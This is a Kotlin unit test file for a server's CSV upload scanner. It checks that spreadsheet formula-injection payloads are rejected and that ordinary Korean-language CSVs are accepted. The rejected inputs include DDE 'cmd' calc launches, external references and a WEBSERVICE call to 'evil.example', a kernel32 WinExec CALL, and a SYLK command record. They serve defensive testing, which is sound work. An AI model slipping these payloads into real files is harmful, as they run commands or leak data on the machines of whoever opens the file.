package backoffice.server.attachment

import backoffice.server.web.ApiException
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.assertDoesNotThrow
import org.junit.jupiter.api.assertThrows

/** CSV 의 위험한 수식 (docs/21. 파일 저장.md §4-8, 보안 점검 F15) */
class CsvScanTest {
    @Test
    fun `프로그램을 부르거나 바깥으로 연결하는 수식과 SYLK 는 거절한다`() {
        for (bad in listOf(
            "=cmd|' /C calc'!A0",
            "a,b\n1,=cmd|' /C calc'!A0",
            "sep=;\na;-1+cmd|' /C a,b'!A0",
            "a,\"=cmd|' /C \"\"a\"\", b\n c'!A0\"",
            "\uFEFF@SUM(1)*cmd|'/C calc'!A0",
            "sep=x\naxb\n1x=cmd|' /C a,b;c'!A0",
            "a, \"\"+cmd|'/C calc'!A0",
            "='\\\\evil\\s\\[a.xls]S'!A1",
            "+'https://evil.example/[a.xls]S'!A1",
            "=WEBSERVICE(\"http://evil.example\")",
            "a,=CALL (\"kernel32\",\"WinExec\")",
            "ID;PWXL;N;E\nC;X1;Y1;K0;ECMD",
        )) {
            assertThrows<ApiException>(bad) { CsvScan.check(bad.toByteArray()) }
        }
    }

    @Test
    fun `보통 CSV 는 받는다`() {
        for (good in listOf(
            "ID,이름,전화\n1,홍길동,+82-10\n2,-,-3.5\n",
            "=HYPERLINK(\"https://example.com\",\"클릭\"),=IMAGE(\"https://example.com/a.png\")",
            "합계,=A1+B1,=SUM(A1:A3),=\"001\"",
            "메모\n- 자세히: https://example.com/a 확인!\n\"그는 \"\"예\"\" 라고, 했다\"",
            "주소,https://example.com/a?b=c|d!\n@담당자,a|b!",
            "",
        )) {
            assertDoesNotThrow { CsvScan.check(good.toByteArray()) }
        }
    }

    @Test
    fun `30MB CSV 도 곧 끝난다`() {
        for (unit in listOf("-", "\"", "=[", "=A1,", "=CALL ")) {
            val raw = unit.repeat(30 * 1024 * 1024 / unit.length).toByteArray()
            val t = System.nanoTime()
            runCatching { CsvScan.check(raw) }
            val ms = (System.nanoTime() - t) / 1_000_000
            assertTrue(ms < 5000, "$unit ${ms}ms")
        }
    }

    @Test
    fun `UTF-16 파일은 탭으로 나눈 칸도 본다 — 엑셀이 그렇게 읽는다`() {
        val inspector = AttachmentInspector()

        fun utf16(text: String) = "\uFEFF$text".toByteArray(Charsets.UTF_16LE)
        assertThrows<ApiException> { inspector.inspect("a.csv", utf16("a\t=cmd|' /C calc'!A0"), setOf(UploadType.CSV)) }
        assertDoesNotThrow { inspector.inspect("a.csv", utf16("이름\t금액\n홍길동\t=SUM(1,2)"), setOf(UploadType.CSV)) }
    }

    @Test
    fun `엑셀이 CP949 로 저장한 CSV · 글자 파일은 받고, 위험한 수식과 글자가 아닌 내용은 거절한다`() {
        val inspector = AttachmentInspector()

        fun cp949(text: String) = text.toByteArray(ZipLayout.CP949)

        fun ok(
            name: String,
            raw: ByteArray,
        ) = inspector.inspect(name, raw, setOf(UploadType.CSV, UploadType.TXT))
        val table = "번호,이름,부서\r\n" + (1..50).joinToString("\r\n") { "$it,홍길동,영업지원팀" }
        assertDoesNotThrow { ok("a.csv", cp949(table)) }
        assertDoesNotThrow { ok("a.csv", cp949("가,나")) }
        assertDoesNotThrow { ok("a.txt", cp949("뷁 똠방각하 펲시콜라")) }
        assertThrows<ApiException> { ok("a.csv", cp949("이름,=cmd|' /C calc'!A0")) }
        assertThrows<ApiException> { ok("a.txt", cp949("가나다") + byteArrayOf(1, 2, 3)) }
        assertThrows<ApiException> { ok("a.txt", ByteArray(300) { (it % 255 + 1).toByte() }) }
        assertThrows<ApiException> { ok("a.txt", "MZ".toByteArray() + cp949("가나다")) }
    }
}
